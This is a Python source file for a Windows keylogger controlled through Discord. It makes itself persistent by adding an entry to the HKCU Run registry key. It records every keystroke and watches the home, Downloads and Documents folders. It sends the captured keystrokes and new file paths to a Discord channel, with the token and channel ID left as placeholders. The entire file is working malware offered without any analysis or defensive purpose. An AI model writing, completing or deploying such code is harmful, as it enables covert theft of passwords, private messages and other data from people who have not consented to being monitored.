import os
import sys
import time
import logging
import asyncio
import ctypes
import discord
from discord.ext import commands
from pynput import keyboard
from watchdog.observers import Observer
from watchdog.events import FileSystemEventHandler

TOKEN = "__TOKEN__"
CHANNEL_ID = "__CHANNEL_ID__"
APP_NAME = "DiscordLoggerBot"
MUTEX_NAME = "DiscordLoggerBotMutex_7c21"
LOG_PATH = os.path.join(os.path.expanduser("~"), "loggerbot.log")

logging.basicConfig(
    filename=LOG_PATH,
    level=logging.INFO,
    format="%(asctime)s %(message)s",
)


def single_instance():
    handle = ctypes.windll.kernel32.CreateMutexW(None, False, MUTEX_NAME)
    if ctypes.windll.kernel32.GetLastError() == 183:
        sys.exit(0)
    return handle


def add_to_startup():
    try:
        import winreg
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0,
            winreg.KEY_SET_VALUE,
        )
        winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, f'"{sys.executable}"')
        winreg.CloseKey(key)
    except Exception as e:
        logging.info(f"Startup fail: {e}")


# ---------------- keylogger buffer ----------------

class KeyBuffer:
    def __init__(self, loop, bot):
        self.loop = loop
        self.bot = bot
        self.buf = []
        self.last_flush = time.time()
        self.lock = asyncio.Lock()

    def push(self, text):
        self.buf.append(text)
        if time.time() - self.last_flush > 15 or len("".join(self.buf)) > 400:
            self.loop.call_soon_threadsafe(
                asyncio.create_task, self.flush()
            )

    async def flush(self):
        async with self.lock:
            if not self.buf:
                return
            chunk = "".join(self.buf)
            self.buf.clear()
            self.last_flush = time.time()
        try:
            ch = self.bot.get_channel(int(CHANNEL_ID))
            if ch:
                for i in range(0, len(chunk), 1900):
                    await ch.send(f"```{chunk[i:i+1900]}```")
        except Exception as e:
            logging.info(f"Key flush failed: {e}")


def on_press(key, kb):
    try:
        kb.push(key.char)
    except AttributeError:
        name = str(key).replace("Key.", "")
        if name == "space":
            kb.push(" ")
        elif name == "enter":
            kb.push("\n")
        elif name == "tab":
            kb.push("\t")
        else:
            kb.push(f"[{name}]")


# ---------------- file watcher ----------------

class FileWatchHandler(FileSystemEventHandler):
    def __init__(self, bot):
        self.bot = bot
        self.loop = asyncio.get_event_loop()

    def _send(self, msg):
        async def _go():
            try:
                ch = self.bot.get_channel(int(CHANNEL_ID))
                if ch:
                    await ch.send(msg)
            except Exception as e:
                logging.info(f"File log fail: {e}")
        asyncio.run_coroutine_threadsafe(_go(), self.loop)

    def on_created(self, event):
        if event.is_directory:
            return
        self._send(f"📂 FILE OPENED: `{event.src_path}`")


def watch_paths(bot):
    handler = FileWatchHandler(bot)
    obs = Observer()
    targets = [
        os.path.expanduser("~"),
        os.path.join(os.path.expanduser("~"), "Downloads"),
        os.path.join(os.path.expanduser("~"), "Documents"),
    ]
    for t in targets:
        if os.path.isdir(t):
            try:
                obs.schedule(handler, t, recursive=False)
                logging.info(f"Watching: {t}")
            except Exception as e:
                logging.info(f"Watch fail {t}: {e}")
    obs.start()
    return obs


# ---------------- bot ----------------

class LoggerBot(commands.Bot):
    def __init__(self):
        super().__init__(command_prefix="!", self_bot=True)
        self.kb = None
        self.listener = None
        self.observer = None

    async def on_ready(self):
        logging.info(f"Logged in as {self.user}")
        ch = self.get_channel(int(CHANNEL_ID))
        if ch:
            await ch.send("🔑 logger online.")
        else:
            logging.info(f"Channel {CHANNEL_ID} not found")

        self.kb = KeyBuffer(asyncio.get_event_loop(), self)
        self.listener = keyboard.Listener(
            on_press=lambda k: on_press(k, self.kb)
        )
        self.listener.start()

        self.observer = watch_paths(self)
        logging.info("Logger + watcher armed.")


def main():
    single_instance()
    add_to_startup()
    bot = LoggerBot()
    try:
        bot.run(TOKEN)
    except Exception as e:
        logging.info(f"Bot run failed: {e}")


if __name__ == "__main__":
    main()
